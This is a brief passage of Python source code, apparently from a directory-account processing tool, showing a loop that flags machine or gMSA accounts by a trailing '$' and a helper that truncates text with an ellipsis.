            if sam.endswith("$"):
                acct["_is_machine_or_gmsa"] = True

            filtered.append(acct)

        return filtered

    @staticmethod
    def _truncate(text: str, max_len: int) -> str:
        """Truncate *text* to *max_len* characters, adding ellipsis if needed."""
        if len(text) <= max_len:
            return text
        return text[: max_len - 3] + "..."
